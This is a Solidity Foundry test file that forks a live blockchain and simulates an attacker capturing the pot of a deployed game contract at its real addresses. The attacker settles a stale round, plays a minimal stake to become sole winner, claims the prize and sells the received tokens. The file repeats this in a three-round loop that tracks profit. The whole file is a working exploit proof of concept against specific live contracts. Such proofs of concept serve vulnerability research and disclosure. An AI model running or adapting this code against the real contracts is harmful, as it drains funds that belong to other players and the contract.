// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Test.sol";

interface IOldArena {
    function pot(uint256) external view returns (uint256);
    function currentRound() external view returns (uint256);
    function roundEnd(uint256) external view returns (uint256);
    function roundStart(uint256) external view returns (uint256);
    function SETTLE_DELAY() external view returns (uint256);
    function playerCount(uint256) external view returns (uint256);
    function pendingFlips(uint256) external view returns (uint256);
    function result(uint256) external view returns (
        bool settled, address[3] memory top, int256[3] memory topPoints,
        uint256[3] memory prize, bool[3] memory claimed, address king,
        uint256 kingReign, uint256 kingPrize, bool kingClaimed
    );
    function settle(uint256 round, uint256 maxPlayers) external returns (bool done);
    function play(uint8 move, uint256 minOut, address referrer) external payable;
    function claim(uint256 round) external;
    function bought(uint256, address) external view returns (uint256);
    function points(uint256, address) external view returns (int256);
    function heldToClaim(uint256, address) external view returns (uint256);
    function buybackReserve() external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

interface IHookrRouter {
    struct Swap {
        PoolKey key;
        bool zeroForOne;
        int128 amountSpecified;
        uint128 amountBound;
        uint160 sqrtPriceLimitX96;
        address recipient;
        uint256 deadline;
    }
    function swap(Swap calldata params, address engagement, uint256[] calldata campaigns)
        external payable returns (uint256 amountIn, uint256 amountOut);
}

contract CaptureFreshTest is Test {
    address constant OLD_ARENA = 0x097AcFfB2B247d9492983b3eb1F4a57820D1BAD1;
    address constant PFWA = 0xa934bA4F59070149d37A93F8A002Af79BAe35563;
    address constant HOOKR = 0xC2Bc9a3fe6c4Ce8C2F7EB4655b0869b01D8c93C9;
    address constant ROOT = 0x89c9FB50d1f03192230FFB1c279BB6E7d3Fe6aCc;
    address constant ATTACKER = address(0xA11CE);
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970342;

    IOldArena arena;
    IERC20 token;
    IHookrRouter router;

    uint256 totalPrize;
    uint256 totalSell;
    uint256 totalPlay;
    uint256 totalGas;

    function setUp() public {
        vm.createSelectFork("https://robinhood.drpc.org", 145882698);
        arena = IOldArena(OLD_ARENA);
        token = IERC20(PFWA);
        router = IHookrRouter(HOOKR);
    }

    function _sweepAndLog(uint256 idx) internal {
        uint256 g0 = gasleft();
        uint256 round = arena.currentRound();
        arena.play{value: 0.001 ether}(0, 0, address(0));
        uint256 pfwaOut = token.balanceOf(ATTACKER);
        vm.warp(arena.roundEnd(round) + arena.SETTLE_DELAY() + 1);
        arena.settle(round, 100);
        (bool settled,,,uint256[3] memory prizes,, address king,,,) = arena.result(round);
        require(settled && king == ATTACKER, "not settled/king");
        uint256 beforeClaim = ATTACKER.balance;
        arena.claim(round);
        uint256 prize = ATTACKER.balance - beforeClaim;
        token.approve(HOOKR, type(uint256).max);
        IHookrRouter.Swap memory s = IHookrRouter.Swap({
            key: PoolKey({currency0: address(0), currency1: PFWA, fee: 8388608, tickSpacing: 200, hooks: ROOT}),
            zeroForOne: false,
            amountSpecified: -int128(int256(pfwaOut)),
            amountBound: 1,
            sqrtPriceLimitX96: MAX_SQRT - 1,
            recipient: ATTACKER,
            deadline: block.timestamp
        });
        uint256 beforeSell = ATTACKER.balance;
        router.swap(s, address(0), new uint256[](0));
        uint256 ethSell = ATTACKER.balance - beforeSell;
        uint256 gasUsed = g0 - gasleft();
        emit log_named_uint("loop_idx", idx);
        emit log_named_uint("round", round);
        emit log_named_uint("pfwa_out", pfwaOut);
        emit log_named_uint("prize0", prizes[0]);
        emit log_named_uint("prize_total", prize);
        emit log_named_uint("eth_sell", ethSell);
        emit log_named_uint("loop_gas", gasUsed);
        emit log_named_uint("pot_next_round", arena.pot(arena.currentRound()));
        totalPrize += prize;
        totalSell += ethSell;
        totalPlay += 0.001 ether;
        totalGas += gasUsed;
    }

    function test_capture_one() public {
        emit log_named_uint("fork_block", block.number);
        emit log_named_uint("fork_ts", block.timestamp);
        emit log_named_uint("pot0_start", arena.pot(0));
        emit log_named_uint("eth_start", OLD_ARENA.balance);
        uint256 cr = arena.currentRound();
        emit log_named_uint("currentRound_start", cr);
        emit log_named_uint("roundEnd_start", arena.roundEnd(cr));
        emit log_named_uint("playerCount0", arena.playerCount(0));
        emit log_named_uint("pendingFlips0", arena.pendingFlips(0));
        vm.deal(ATTACKER, 0.01 ether);
        vm.startPrank(ATTACKER);
        uint256 b0 = ATTACKER.balance;
        arena.settle(0, 100);
        emit log_named_uint("pot0_after_settle0", arena.pot(0));
        emit log_named_uint("pot_live_after_settle0", arena.pot(arena.currentRound()));
        emit log_named_uint("buybackReserve", arena.buybackReserve());
        _sweepAndLog(0);
        vm.stopPrank();
        emit log_named_int("net_before_gas", int256(totalPrize + totalSell) - int256(totalPlay));
        emit log_named_uint("final_balance", ATTACKER.balance);
        assertEq(ATTACKER.balance, b0 - totalPlay + totalPrize + totalSell);
    }

    function test_capture_three_loops() public {
        vm.deal(ATTACKER, 0.02 ether);
        vm.startPrank(ATTACKER);
        uint256 gs = gasleft();
        arena.settle(0, 100);
        emit log_named_uint("settle0_gas", gs - gasleft());
        _sweepAndLog(0);
        _sweepAndLog(1);
        _sweepAndLog(2);
        vm.stopPrank();
        emit log_named_int("total_pnl_before_gas", int256(totalPrize + totalSell) - int256(totalPlay));
        emit log_named_uint("sum_prize", totalPrize);
        emit log_named_uint("sum_sell", totalSell);
        emit log_named_uint("sum_play", totalPlay);
        emit log_named_uint("sum_gas", totalGas);
        emit log_named_uint("final_bal", ATTACKER.balance);
    }

    function test_negative_controls() public {
        vm.expectRevert();
        arena.claim(0);
        uint256 cr = arena.currentRound();
        vm.expectRevert();
        arena.settle(cr, 100);
        arena.settle(0, 100);
        vm.expectRevert();
        arena.settle(0, 100);
        uint256 r = arena.currentRound();
        vm.warp(arena.roundEnd(r) + arena.SETTLE_DELAY() + 1);
        arena.settle(r, 100);
        (bool settled,,,,, address king,,,) = arena.result(r);
        assertTrue(settled);
        assertEq(king, address(0));
    }
}
